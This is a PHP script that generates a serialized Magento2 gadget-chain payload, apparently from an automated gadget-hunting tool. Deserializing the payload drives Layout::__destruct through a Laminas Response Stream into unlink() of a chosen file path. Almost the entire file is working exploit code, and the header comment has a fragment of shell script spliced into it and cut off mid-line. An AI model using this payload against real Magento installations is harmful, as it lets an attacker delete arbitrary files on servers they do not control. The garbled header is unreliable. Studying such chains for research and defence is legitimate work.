<?php
/**
 * PHP deserialization-chain payload generator
 * project: magento2  chain: fd-layout-laminas-stream
 * chain: FD-04: Magento\Framework\View\Layout::__destruct() -> _update->__destruct() -> unlink() set -u ROOT=$(cd "$(dirname "$0")/../.." && pwd); cd "$ROOT" \|\| exit 1 PHP=${EXH_PHP:-/data/phpggc-hunt/bin/php}; H=/data/phpggc-hun
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fd-layout-laminas-stream.php > payload.ser
 */

namespace Magento\Framework\View {
#[\AllowDynamicProperties]
class Layout {
    public $_xml;
    public $_elementClass;
    public $_xpathExtends;
    public $_update;
    public $_blocks;
    public $_output;
    public $sharedBlocks;
    public $_renderingOutput;
    public $_renderElementCache;
    public $structure;
    public $_renderers;
    public $_eventManager;
    public $_processorFactory;
    public $messageManager;
    public $isPrivate;
    public $themeResolver;
    public $readerPool;
    public $cacheable;
    public $generatorPool;
    public $builder;
    public $cache;
    public $readerContextFactory;
    public $generatorContextFactory;
    public $readerContext;
    public $appState;
    public $logger;
    public $serializer;
    public $cacheLifetime;
    public $isCacheableCache;
}
}

namespace Laminas\Http\Response {
#[\AllowDynamicProperties]
class Stream {
    public $metadata;
    public $content;
    public $version;
    public $headers;
    public $recommendedReasonPhrases;
    public $statusCode;
    public $reasonPhrase;
    public $contentLength;
    public $contentStreamed;
    public $stream;
    public $streamName;
    public $cleanup;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Magento\\Framework\\View\\Layout'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00_xml", "\x00*\x00_elementClass", "\x00*\x00_xpathExtends", "\x00*\x00_update", "\x00*\x00_blocks", "\x00*\x00_output", "\x00*\x00sharedBlocks", "\x00*\x00_renderingOutput", "\x00*\x00_renderElementCache", "\x00*\x00structure", "\x00*\x00_renderers", "\x00*\x00_eventManager", "\x00*\x00_processorFactory", "\x00*\x00messageManager", "\x00*\x00isPrivate", "\x00*\x00themeResolver", "\x00*\x00readerPool", "\x00*\x00cacheable", "\x00*\x00generatorPool", "\x00*\x00builder", "\x00*\x00cache", "\x00*\x00readerContextFactory", "\x00*\x00generatorContextFactory", "\x00*\x00readerContext", "\x00*\x00appState", "\x00*\x00logger", "\x00Magento\\Framework\\View\\Layout\x00serializer", "\x00Magento\\Framework\\View\\Layout\x00cacheLifetime", "\x00Magento\\Framework\\View\\Layout\x00isCacheableCache"];
setp($v1, "_xml", null);
setp($v1, "_elementClass", "Magento\\Framework\\Simplexml\\Element");
setp($v1, "_xpathExtends", "//*[@extends]");
$v5 = (new \ReflectionClass('Laminas\\Http\\Response\\Stream'))->newInstanceWithoutConstructor();
$v5->__props = ["\x00*\x00metadata", "\x00*\x00content", "\x00*\x00version", "\x00*\x00headers", "\x00*\x00recommendedReasonPhrases", "\x00*\x00statusCode", "\x00*\x00reasonPhrase", "\x00*\x00contentLength", "\x00*\x00contentStreamed", "\x00*\x00stream", "\x00*\x00streamName", "\x00*\x00cleanup"];
setp($v5, "metadata", []);
setp($v5, "content", "");
setp($v5, "version", "1.1");
setp($v5, "headers", null);
setp($v5, "recommendedReasonPhrases", [100 => "Continue", 101 => "Switching Protocols", 102 => "Processing", 200 => "OK", 201 => "Created", 202 => "Accepted", 203 => "Non-Authoritative Information", 204 => "No Content", 205 => "Reset Content", 206 => "Partial Content", 207 => "Multi-status", 208 => "Already Reported", 226 => "IM Used", 300 => "Multiple Choices", 301 => "Moved Permanently", 302 => "Found", 303 => "See Other", 304 => "Not Modified", 305 => "Use Proxy", 306 => "Switch Proxy", 307 => "Temporary Redirect", 308 => "Permanent Redirect", 400 => "Bad Request", 401 => "Unauthorized", 402 => "Payment Required", 403 => "Forbidden", 404 => "Not Found", 405 => "Method Not Allowed", 406 => "Not Acceptable", 407 => "Proxy Authentication Required", 408 => "Request Time-out", 409 => "Conflict", 410 => "Gone", 411 => "Length Required", 412 => "Precondition Failed", 413 => "Content Too Large", 414 => "URI Too Long", 415 => "Unsupported Media Type", 416 => "Range Not Satisfiable", 417 => "Expectation Failed", 418 => "I'm a teapot", 422 => "Unprocessable Content", 423 => "Locked", 424 => "Failed Dependency", 425 => "Too Early", 426 => "Upgrade Required", 428 => "Precondition Required", 429 => "Too Many Requests", 431 => "Request Header Fields Too Large", 444 => "Connection Closed Without Response", 451 => "Unavailable For Legal Reasons", 499 => "Client Closed Request", 500 => "Internal Server Error", 501 => "Not Implemented", 502 => "Bad Gateway", 503 => "Service Unavailable", 504 => "Gateway Timeout", 505 => "HTTP Version not supported", 506 => "Variant Also Negotiates", 507 => "Insufficient Storage", 508 => "Loop Detected", 510 => "Not Extended", 511 => "Network Authentication Required", 599 => "Network Connect Timeout Error"]);
setp($v5, "statusCode", 200);
setp($v5, "reasonPhrase", null);
setp($v5, "contentLength", null);
setp($v5, "contentStreamed", 0);
setp($v5, "stream", null);
setp($v5, "streamName", "/data/phpggc-hunt/projects/magento2/exh/work/fd-layout-laminas-stream.txt");
setp($v5, "cleanup", true);
setp($v1, "_update", $v5);
setp($v1, "_blocks", []);
setp($v1, "_output", []);
setp($v1, "sharedBlocks", []);
setp($v1, "_renderingOutput", null);
setp($v1, "_renderElementCache", []);
setp($v1, "structure", null);
setp($v1, "_renderers", []);
setp($v1, "_eventManager", null);
setp($v1, "_processorFactory", null);
setp($v1, "messageManager", null);
setp($v1, "isPrivate", false);
setp($v1, "themeResolver", null);
setp($v1, "readerPool", null);
setp($v1, "cacheable", null);
setp($v1, "generatorPool", null);
setp($v1, "builder", null);
setp($v1, "cache", null);
setp($v1, "readerContextFactory", null);
setp($v1, "generatorContextFactory", null);
setp($v1, "readerContext", null);
setp($v1, "appState", null);
setp($v1, "logger", null);
setp($v1, "serializer", null);
setp($v1, "cacheLifetime", null);
setp($v1, "isCacheableCache", null);

echo hunt_ws($v1);
}
